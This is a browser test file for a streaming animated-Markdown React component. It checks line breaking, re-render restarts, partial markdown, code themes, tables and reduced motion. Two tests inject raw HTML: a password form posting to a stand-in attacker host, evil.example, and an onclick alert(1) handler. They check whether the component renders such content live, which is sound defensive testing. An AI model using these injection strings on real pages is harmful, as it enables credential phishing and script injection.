import React from "react";
import { createRoot } from "react-dom/client";
import { flushSync } from "react-dom";
import { AnimatedMarkdown as A } from "flowtoken";
import { doc, chunks } from "./doc.js";
import github from "react-syntax-highlighter/dist/esm/styles/hljs/github";
import docco from "react-syntax-highlighter/dist/esm/styles/hljs/docco";
const mount = (w = 640) => { const el = document.createElement("div"); el.style.cssText = `width:${w}px;font:16px/24px Arial`; document.body.append(el);
  let failed = null; const root = createRoot(el, { onUncaughtError: (e) => { failed = e.message.slice(0, 160); } });
  return { el, show: (x) => flushSync(() => root.render(x)), failed: () => failed, end: () => { root.unmount(); el.remove(); } }; };
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const T = {};
T["words split across two lines (diff)"] = () => {
  const m = mount(320); let s = "", bad = 0, words = 0;
  for (const c of chunks("Understanding asynchronous communication requires considerable familiarity with concurrency primitives and unpredictable distributed infrastructure. ".repeat(4))) { s += c; m.show(<A content={s} />); }
  const sp = [...m.el.querySelectorAll("p > span")];
  for (let i = 1; i < sp.length; i++) if (/\S$/.test(sp[i - 1].textContent) && /^\S/.test(sp[i].textContent)) { words++; if (sp[i].getBoundingClientRect().top > sp[i - 1].getBoundingClientRect().top + 5) bad++; }
  m.end(); return `${bad} words broken over a line end, no hyphen (${words} joins)`;
};
T["a big chunk jumps to its own line (diff)"] = () => {
  const m = mount(400), a = "It depends. ", b = "The answer changes with the size of the data, the network between the two machines, and how often the cache is cold.";
  m.show(<A content={a} />); m.show(<A content={a + b} />);
  const [x, y] = m.el.querySelectorAll("p > span"), X = x.getBoundingClientRect(), Y = y.getBoundingClientRect(); m.end();
  return `first chunk ends at ${Math.round(X.right - X.left)} of 400 px, second starts ${Y.top >= X.bottom - 2 ? "on a new line" : "beside it"}`;
};
const restarts = async (render, after) => { const m = mount(); let n = 0; m.show(render("First paragraph.\n\nSecond")); const p = m.el.querySelector("p"); await wait(30);
  m.el.addEventListener("animationstart", (e) => { if (e.target.textContent.includes("First")) n++; });
  let s = "First paragraph.\n\nSecond"; for (let i = 0; i < 10; i++) { s += " word"; m.show(render(s)); await wait(30); }
  const same = m.el.querySelector("p") === p; m.end(); return `finished first paragraph restarted ${n} times in 10 tokens, DOM ${same ? "kept" : "thrown away"}`; };
T["inline customComponents (#23)"] = () => restarts((c) => <A content={c} customComponents={{ note: ({ children }) => <b>{children}</b> }} />);
T["stable customComponents"] = () => { const cc = { note: ({ children }) => <b>{children}</b> }; return restarts((c) => <A content={c} customComponents={cc} />); };
T["animation set to null when done"] = () => { const m = mount(), c = doc(3000); m.show(<A content={c} />); const p = m.el.querySelector("p"); m.show(<A content={c} animation={null} />); const r = m.el.querySelector("p") === p ? "DOM kept" : "whole message unmounted and rebuilt"; m.end(); return r; };
T["animation switched to 'none'"] = () => { const m = mount(); m.show(<A content="Hello there" />); try { m.show(<A content="Hello there" animation="none" />); } catch (e) { return "threw " + e.message; } const r = m.failed(); m.end(); return r ? "CRASH: " + r : "ok"; };
T["partial markdown visible (#5)"] = () => { const m = mount(); let s = "", n = 0, N = 0; for (const c of chunks("Use **strong emphasis here** and [a link to the docs](https://example.com/a/long/path) with `inline code` in a line.", 4)) { s += c; m.show(<A content={s} />); N++; if (/\*\*|\]\(|`/.test(m.el.textContent) || /\[[^\]]*$/.test(m.el.textContent)) n++; } m.end(); return `raw syntax on screen in ${n} of ${N} updates`; };
T["content replaced (diff)"] = () => { const m = mount(); m.show(<A content="Hello world" />); m.show(<A content="Oh, Hello world!" />); const t = m.el.textContent; m.end(); return `asked for "Oh, Hello world!", shows "${t}"`; };
T["final text after streaming equals static"] = () => { const c = doc(4000), m = mount(); let s = ""; for (const x of chunks(c, 7)) { s += x; m.show(<A content={s} />); } const a = m.el.textContent; m.end(); const k = mount(); k.show(<A content={c} />); const b = k.el.textContent; k.end(); return a === b ? "equal" : `DIFFERENT (${a.length} vs ${b.length} characters)`; };
T["copy button without Tailwind"] = () => { const m = mount(); m.show(<A content={"Text\n\nText\n\n```js\nlet a = 1\n```"} />); const b = m.el.querySelector("button").getBoundingClientRect(), p = m.el.querySelector("pre pre, pre div pre").getBoundingClientRect(); const r = `button at y ${Math.round(b.top)}, its code block at y ${Math.round(p.top)}`; m.end(); return r; };
const colours = (style) => { const m = mount(); m.show(<A codeStyle={style} content={"```js\nconst a = 'x'; // note\nreturn 12\n```"} />); const n = new Set([...m.el.querySelectorAll("pre pre span, pre div span")].map((e) => getComputedStyle(e).color)).size; m.end(); return n; };
T["code themes (#22)"] = () => `default ${colours()} colours, hljs github theme ${colours(github)} colours; docco import has .docco: ${!!docco.docco}`;
T["raw HTML from the model"] = () => { const m = mount(); m.show(<A content={'Hi\n\n<style>.victim{display:none}</style>\n\n<iframe src="about:blank"></iframe>\n\n<form action="https://evil.example"><input name="password"></form>'} />); const r = ["style", "iframe", "form", "input"].filter((t) => m.el.querySelector(t)); const f = m.failed(); m.end(); return `rendered live: ${r.join(", ")}${f ? "; " + f : ""}`; };
T["raw HTML with an event handler"] = () => { const m = mount(); m.show(<A content={'<b onclick="alert(1)">x</b>'} />); const r = m.failed() || m.el.innerHTML.slice(0, 200); m.end(); return r; };
T["math (#24)"] = () => { const m = mount(); m.show(<A content={"Euler $e^{ix}$"} />); const t = m.el.textContent; m.end(); return `shows "${t}"`; };
T["table markup"] = () => { const m = mount(); m.show(<A content={"| a | b |\n|---|---|\n| 1 | 2 |"} />); const h = m.el.querySelector("tbody tr").innerHTML.replace(/style="[^"]*"/g, ""); m.end(); return h; };
T["reduced motion respected"] = () => matchMedia("(prefers-reduced-motion: reduce)").matches ? (() => { const m = mount(); m.show(<A content="Hi" />); const n = m.el.getAnimations({ subtree: true }).filter((a) => a.playState === "running").length; m.end(); return n ? `no, ${n} animation still runs` : "yes"; })() : "not set";
window.run = async () => { const o = {}; for (const [k, f] of Object.entries(T)) { try { o[k] = await f(); } catch (e) { o[k] = "threw " + e.message.slice(0, 200); } } return o; };
